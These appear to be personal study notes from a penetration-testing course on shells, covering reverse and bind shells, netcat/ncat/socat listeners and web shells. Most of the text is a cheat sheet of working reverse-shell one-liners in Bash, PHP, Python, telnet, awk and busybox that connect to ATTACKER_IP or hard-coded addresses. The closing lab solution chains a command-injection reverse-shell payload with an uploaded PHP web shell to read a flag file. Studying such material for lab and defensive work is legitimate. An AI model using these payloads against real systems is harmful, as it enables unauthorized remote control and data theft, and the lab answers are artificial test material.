	used to remotely control systems
	used for:
		Remote System Control
		Privilege Escalation
		Data Exfiltration
		Persistence and Mainenance Access
		Post-Exploitation Activities
		Access Other Systems on the Network

###### Reverse Shell
	"connect back shell"
	connection initiates from the target machine to attackers machine
	How they work:
	set up a Netcat (nc) Listener
		e.g. nc -lvnp 443
		-l -> listen/wait ; -v -> verbose
		-n -> prevents DNS lookup
		-p -> port
		any port can be used but attackers and pentester tend to use known ports
		by other applications like 53,80,8080,443,139,445 to avoid detection
	Gaining Reverse Shell Access
		after listener is in place attacker should execute
		reverse shell payload
	Attacker Receives the Shell
		once the payload is executed the attacker will receive a reverse shell
		allowing them to execute commands as if they were logging into a regular
		terminal in the OS.
###### Bind Shells
	will bind a port of the compromised system and listen for a connection
	used when the compromised target does not allow outgoing connectors
	less popular since it needs to remain active and listen for connections which 
	can lead to detection
	Listening to ports below 1024 will require netcat to be executed with elevated
	privileges
	
###### Shell Listeners
	Utilities that will let us handle connections

	Rlwrap
		small utility that uses GNU to provide editing keyboard and history
		e.g.: rlwrap nc -lvnp 443
		wraps nc with rlwrap allows for features like arrow keys and history

	Ncat
		improved version of Netcat
		provides extra features like encryption
		e.g.: ncat -lvnp 4444
		--ssl enables ssl encryption for the listener

	Socat
		allows to create a socket connection between two data sources
		e.g.:socat -d -d TCP-LISTEN:443 STDOUT
		-d for verbose output -d -d increase verbosity of the commands

###### Web Shell
	script supported by a compromised server that executes commands through the web
	server itself.
	https://www.r57shell.net/index.php
#### Shell Payloads
	command or script that exposes a shell to an incoming connection or send a 
	connection
###### Bash
	Normal Bash Reverse Shell
	bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1 
        initiates an interactive bash shell that redirects input and output
        through a TCP connection to the attackers IP
    Bash Read Line Reverse Shell
    exec 5<>/dev/tcp/ATTACKER_IP/443; cat <&5 | while read line; do $line 2>&5 >&5;
     done 
        creates a new file descriptor and connects to a TCP socket
        will read and execute commands from that socket
    Bash With File Descriptor 196 Reverse Shell
    0<&196;exec 196<>/dev/tcp/ATTACKER_IP/443; sh <&196 >&196 2>&196 
        uses a file descriptor to establish TCP connection
    Bash With File Descriptor 5 Reverse Shell
    bash -i 5<> /dev/tcp/ATTACKER_IP/443 0<&5 1>&5 2>&5
		opens a shell but uses a file descriptor for input and output

###### PHP
	PHP Reverse Shell Using the exec Function
	php -r '$sock=fsockopen("ATTACKER_IP",443);exec("sh <&3 >&3 2>&3");' 
         creates a socket connection to the attacker's IP
         uses the `exec` function to execute a shell
	PHP Reverse Shell Using the shell_exec Function
	php -r '$sock=fsockopen("ATTACKER_IP",443);shell_exec("sh <&3 >&3 2>&3");'
		Similar to the previous command, but uses the `shell_exec` function.
	PHP Reverse Shell Using the system Function
	php -r '$sock=fsockopen("ATTACKER_IP",443);system("sh <&3 >&3 2>&3");' 
        This reverse shell employs the `system` function, which executes 
        the command and outputs the result to the browser
    PHP Reverse Shell Using the passthru Function
	  php -r '$sock=fsockopen("ATTACKER_IP",443);passthru("sh <&3 >&3 2>&3");'
		The `passthru` function executes a command and sends raw output back 
		to the browser. This is useful when working with binary data
    PHP Reverse Shell Using the popen Function
    php -r '$sock=fsockopen("ATTACKER_IP",443);popen("sh <&3 >&3 2>&3", "r");' 
        This reverse shell uses `popen` to open a process file pointer
         allowing the shell to be executed.

###### Python
	require using python -c to run indicated by placeholder PY-C
	Python Reverse Shell by Exporting Environment Variables
		export RHOST="ATTACKER_IP"; export RPORT=443; PY-C 'import 
		sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),
		int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in 
		(0,1,2)];pty.spawn("bash")' 
    Python Reverse Shell Using the subprocess Module
	    PY-C 'import socket,subprocess,os;
	    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
	    s.connect(("10.4.99.209",443));os.dup2(s.fileno(),0); 
	    os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("bash")' 
    Short Python Reverse Shell
	    PY-C 'import os,pty,socket;s=socket.socket();
	    s.connect(("ATTACKER_IP",443));[os.dup2(s.fileno(),f)
	    for f in(0,1,2)];pty.spawn("bash")'

 ###### Other
	 Telnet
	 TF=$(mktemp -u); mkfifo $TF && telnet ATTACKER_IP443 0<$TF | sh 1>$TF

    AWK
    awk 'BEGIN {s = "/inet/tcp/0/ATTACKER_IP/443"; while(42) 
    { do{ printf "shell>" |& s; s |& getline c; if(c)
    { while ((c |& getline) > 0) print $0 |& s; close(c); } } 
    while(c != "exit") close(s); }}' /dev/null

	BusyBox
	busybox nc ATTACKER_IP 443 -e sh

###### Solving the Practical Task
	1. Open a ncat connection : nc -lvnp 443
	2. inject a reverse shell into the web application
		 ;rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f 
		 | sh -i 2>&1 | nc 10.112.119.240 443 >/tmp/f;
	3. search for the flag

	4. Create a shell.php using the basic php example shell
	5. Upload the file to the webserver
	6. go to /uploads/shell.php
	7. use ?cmd= ls / and ?cmd= cat /flag.txt in the url to get the flag

 